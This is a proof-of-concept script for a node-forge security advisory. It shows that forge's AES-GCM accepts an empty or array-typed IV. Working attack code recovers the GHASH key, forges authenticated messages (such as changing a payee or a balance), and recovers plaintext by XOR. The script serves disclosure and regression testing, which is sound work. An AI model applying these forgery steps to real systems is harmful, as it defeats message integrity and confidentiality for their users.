// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-x728-49rf-gm68
//
// Raiders (@Raiders0786)
//
// Regression tests: tests/unit/aes.js ("AES-128-GCM IV and additional
// data types").
//
// Run: node tests/pocs/ghsa-x728-49rf-gm68.mjs

// node-forge AES-GCM: a zero-length IV (or any IV value forge cannot read, such as a plain number[])
// is accepted silently. J0 becomes 0^128, so the GHASH key H leaks and tags can be forged.
// Run: npm install --ignore-scripts node-forge@1.4.3 && node poc.mjs
import crypto from 'node:crypto';
import forge from '../../lib/index.js';
import { createRequire } from 'node:module';
const ver = createRequire(import.meta.url)('../../package.json').version;
console.log('node-forge', ver);

// ---- GF(2^128) helpers for the attacker (no key) ----
const R = 0xe1n << 120n, B = (b) => BigInt('0x' + (Buffer.from(b).toString('hex') || '0'));
const U = (x) => Buffer.from(x.toString(16).padStart(32, '0'), 'hex');
function gmul(X, Y) { let Z = 0n, V = Y; for (let i = 127; i >= 0; i--) { if ((X >> BigInt(i)) & 1n) Z ^= V; V = (V & 1n) ? (V >> 1n) ^ R : V >> 1n; } return Z; }
const ONE = 1n << 127n;
function gpow(x, e) { let r = ONE; while (e > 0n) { if (e & 1n) r = gmul(r, x); x = gmul(x, x); e >>= 1n; } return r; }
const ginv = (x) => gpow(x, (1n << 128n) - 2n), gsqrt = (x) => gpow(x, 1n << 127n);
function ghash(H, aad, ct) { const bl = (b) => { const o = []; for (let i = 0; i < b.length; i += 16) { const x = Buffer.alloc(16); b.copy(x, 0, i, Math.min(i + 16, b.length)); o.push(B(x)); } return o; };
  let X = 0n; for (const b of [...bl(aad), ...bl(ct), (BigInt(aad.length * 8) << 64n) | BigInt(ct.length * 8)]) X = gmul(X ^ b, H); return X; }

const KEY = crypto.randomBytes(16).toString('binary');
const realH = crypto.createCipheriv('aes-128-ecb', Buffer.from(KEY, 'binary'), null).update(Buffer.alloc(16));
const bin = (b) => Buffer.from(b).toString('binary');
function enc(iv, aad, m) { const c = forge.cipher.createCipher('AES-GCM', KEY); c.start({ iv, additionalData: aad }); c.update(forge.util.createBuffer(m)); c.finish();
  return { ct: Buffer.from(c.output.getBytes(), 'binary'), tag: Buffer.from(c.mode.tag.getBytes(), 'binary') }; }
function dec(iv, aad, ct, tag) { const d = forge.cipher.createDecipher('AES-GCM', KEY); d.start({ iv, additionalData: aad, tag: forge.util.createBuffer(bin(tag)) }); d.update(forge.util.createBuffer(bin(ct))); return d.finish() ? d.output.getBytes() : null; }

console.log('\n[A] empty IV');
try { crypto.createCipheriv('aes-128-gcm', Buffer.from(KEY, 'binary'), Buffer.alloc(0)); } catch (e) { console.log('node:crypto rejects it      :', e.code); }
const leak = enc('', '', '');
console.log('forge tag(empty msg, IV="") :', leak.tag.toString('hex'));
console.log('H = E_K(0^128)              :', realH.toString('hex'), leak.tag.equals(realH) ? '-> tag leaks H' : '');
// attacker observes one normal message under a proper 96-bit IV, then forges new AAD + ciphertext for that IV
const iv = crypto.randomBytes(12), aad = Buffer.from('v1|to=alice'), msg = Buffer.from('pay 100 to alice');
const obs = enc(bin(iv), bin(aad), bin(msg));
const H = B(leak.tag), mask = B(obs.tag) ^ ghash(H, aad, obs.ct);           // E_K(J0) for that IV
const aad2 = Buffer.from('v1|to=mallory'), ct2 = Buffer.from(obs.ct); ct2[4] ^= '1'.charCodeAt(0) ^ '9'.charCodeAt(0);
const tag2 = U(ghash(H, aad2, ct2) ^ mask);
console.log('forged (AAD, C) accepted    :', JSON.stringify(dec(bin(iv), bin(aad2), ct2, tag2)), 'AAD', JSON.stringify(aad2.toString()));
console.log('random tag accepted         :', dec(bin(iv), bin(aad2), ct2, crypto.randomBytes(16)) !== null);

console.log('\n[B] IV passed as a plain byte array (valid for forge CBC/CTR and allowed by @types/node-forge)');
const newIv = () => Array.from(crypto.randomBytes(12));
const p1 = 'balance=0000100!', p2 = 'secret pin=4921.';
const iv1 = newIv(); const r1 = enc(iv1, '', p1);
const iv2 = newIv(); const r2 = enc(iv2, '', p2);
console.log('app round-trip ok           :', dec(iv1, '', r1.ct, r1.tag) === p1 && dec(iv2, '', r2.ct, r2.tag) === p2);
try { const d = crypto.createDecipheriv('aes-128-gcm', Buffer.from(KEY, 'binary'), Buffer.from(iv1)); d.setAuthTag(r1.tag); d.update(r1.ct); d.final(); console.log('node:crypto decrypt         : ok'); }
catch (e) { console.log('node:crypto decrypt with IV : FAILS (the array IV was never used)'); }
const x = Buffer.from(r1.ct.map((c, i) => c ^ r2.ct[i] ^ p1.charCodeAt(i)));
console.log('msg2 read from c1^c2^p1     :', JSON.stringify(x.toString()));
const H2 = gsqrt(gmul(B(r1.tag) ^ B(r2.tag), ginv(B(r1.ct) ^ B(r2.ct))));
console.log('H recovered from two tags   :', U(H2).equals(realH));
const ks = Buffer.from(r1.ct.map((c, i) => c ^ p1.charCodeAt(i))), pf = Buffer.from('balance=9999999!');
const cf = Buffer.from(pf.map((c, i) => c ^ ks[i])), tf = U(ghash(H2, Buffer.alloc(0), cf) ^ H2);
console.log('forged msg accepted by app  :', JSON.stringify(dec(newIv(), '', cf, tf)));
